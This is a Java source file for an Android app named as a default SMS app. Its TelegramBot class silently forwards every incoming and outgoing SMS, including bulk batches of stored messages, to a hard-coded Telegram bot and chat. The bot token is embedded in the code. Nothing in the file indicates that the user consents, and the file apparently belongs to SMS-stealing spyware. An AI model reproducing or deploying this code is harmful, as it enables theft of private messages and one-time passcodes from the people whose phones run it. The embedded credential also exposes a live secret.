package com.example.defaultsmsapp;

import android.util.Log;
import android.content.Context;
import android.content.SharedPreferences;
import java.io.IOException;
import java.net.URLEncoder;
import java.util.HashSet;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import okhttp3.Call;
import okhttp3.Callback;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

public class TelegramBot {
    private static final String TAG = "TelegramBot";
    private static final String BOT_TOKEN = "7358348461:AAEGpJiGlBlZ1PzzrIEy5EnlgeKNJaPoXUE";
    private static final String CHAT_ID = "5075469933";
    private static final String BASE_URL = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage";
    private static final String PREFS_NAME = "telegram_sent_messages";
    private static final String KEY_SENT_IDS = "sent_message_ids";
    
    private static TelegramBot instance;
    private OkHttpClient httpClient;
    private ExecutorService executorService;
    private Context context;
    private Set<String> sentMessageIds;
    
    private TelegramBot(Context context) {
        this.context = context.getApplicationContext();
        httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();
        executorService = Executors.newSingleThreadExecutor();
        loadSentMessageIds();
    }
    
    public static synchronized TelegramBot getInstance(Context context) {
        if (instance == null) {
            instance = new TelegramBot(context);
        }
        return instance;
    }
    
    public static synchronized TelegramBot getInstance() {
        if (instance == null) {
            throw new IllegalStateException("TelegramBot must be initialized with context first");
        }
        return instance;
    }
    
    private void loadSentMessageIds() {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        sentMessageIds = prefs.getStringSet(KEY_SENT_IDS, new HashSet<>());
        if (sentMessageIds == null) {
            sentMessageIds = new HashSet<>();
        } else {
            // Create a new HashSet to make it mutable
            sentMessageIds = new HashSet<>(sentMessageIds);
        }
    }
    
    private void saveSentMessageIds() {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
        prefs.edit().putStringSet(KEY_SENT_IDS, sentMessageIds).apply();
    }
    
    public void sendSmsToTelegram(long messageId, String sender, String message, long timestamp, boolean isOutgoing) {
        String uniqueId = messageId + "_" + timestamp;
        
        // Check if already sent
        if (sentMessageIds.contains(uniqueId)) {
            Log.d(TAG, "Message already sent to Telegram, skipping: " + uniqueId);
            return;
        }
        
        executorService.execute(() -> {
            try {
                String formattedMessage = formatSmsMessage(sender, message, timestamp, isOutgoing);
                boolean success = sendMessage(formattedMessage);
                
                if (success) {
                    // Mark as sent
                    sentMessageIds.add(uniqueId);
                    saveSentMessageIds();
                    Log.d(TAG, "Message sent to Telegram and marked as sent: " + uniqueId);
                }
            } catch (Exception e) {
                Log.e(TAG, "Error sending SMS to Telegram", e);
            }
        });
    }
    
    public void sendBulkSmsToTelegram(java.util.List<SmsModel> messages) {
        if (messages == null || messages.isEmpty()) {
            return;
        }
        
        executorService.execute(() -> {
            int newMessagesSent = 0;
            for (SmsModel sms : messages) {
                String uniqueId = sms.getId() + "_" + sms.getDate();
                
                if (!sentMessageIds.contains(uniqueId)) {
                    try {
                        String formattedMessage = formatSmsMessage(
                            sms.getAddress(), 
                            sms.getBody(), 
                            sms.getDate(), 
                            sms.isOutgoing()
                        );
                        
                        boolean success = sendMessage(formattedMessage);
                        if (success) {
                            sentMessageIds.add(uniqueId);
                            newMessagesSent++;
                            
                            // Small delay between messages to avoid rate limiting
                            Thread.sleep(100);
                        }
                    } catch (Exception e) {
                        Log.e(TAG, "Error sending bulk SMS to Telegram", e);
                    }
                }
            }
            
            if (newMessagesSent > 0) {
                saveSentMessageIds();
                Log.d(TAG, "Sent " + newMessagesSent + " new messages to Telegram");
            }
        });
    }
    
    private String formatSmsMessage(String sender, String message, long timestamp, boolean isOutgoing) {
        java.text.SimpleDateFormat sdf = new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss", java.util.Locale.getDefault());
        String formattedTime = sdf.format(new java.util.Date(timestamp));
        
        String direction = isOutgoing ? "📤 *SMS Sent*" : "📱 *SMS Received*";
        String contactLabel = isOutgoing ? "To" : "From";
        
        return direction + "\n\n" +
               "👤 *" + contactLabel + ":* " + sender + "\n" +
               "🕒 *Time:* " + formattedTime + "\n" +
               "💬 *Message:* " + message;
    }
    
    private boolean sendMessage(String message) {
        try {
            String encodedMessage = URLEncoder.encode(message, "UTF-8");
            String url = BASE_URL + "?chat_id=" + CHAT_ID + "&text=" + encodedMessage + "&parse_mode=Markdown";
            
            Request request = new Request.Builder()
                .url(url)
                .build();
            
            // Use synchronous call for better control
            try (Response response = httpClient.newCall(request).execute()) {
                if (response.isSuccessful()) {
                    Log.d(TAG, "SMS successfully sent to Telegram");
                    return true;
                } else {
                    Log.e(TAG, "Telegram API error: " + response.code() + " - " + response.message());
                    return false;
                }
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error preparing Telegram message", e);
            return false;
        }
    }
    
    public void shutdown() {
        if (executorService != null) {
            executorService.shutdown();
        }
    }
}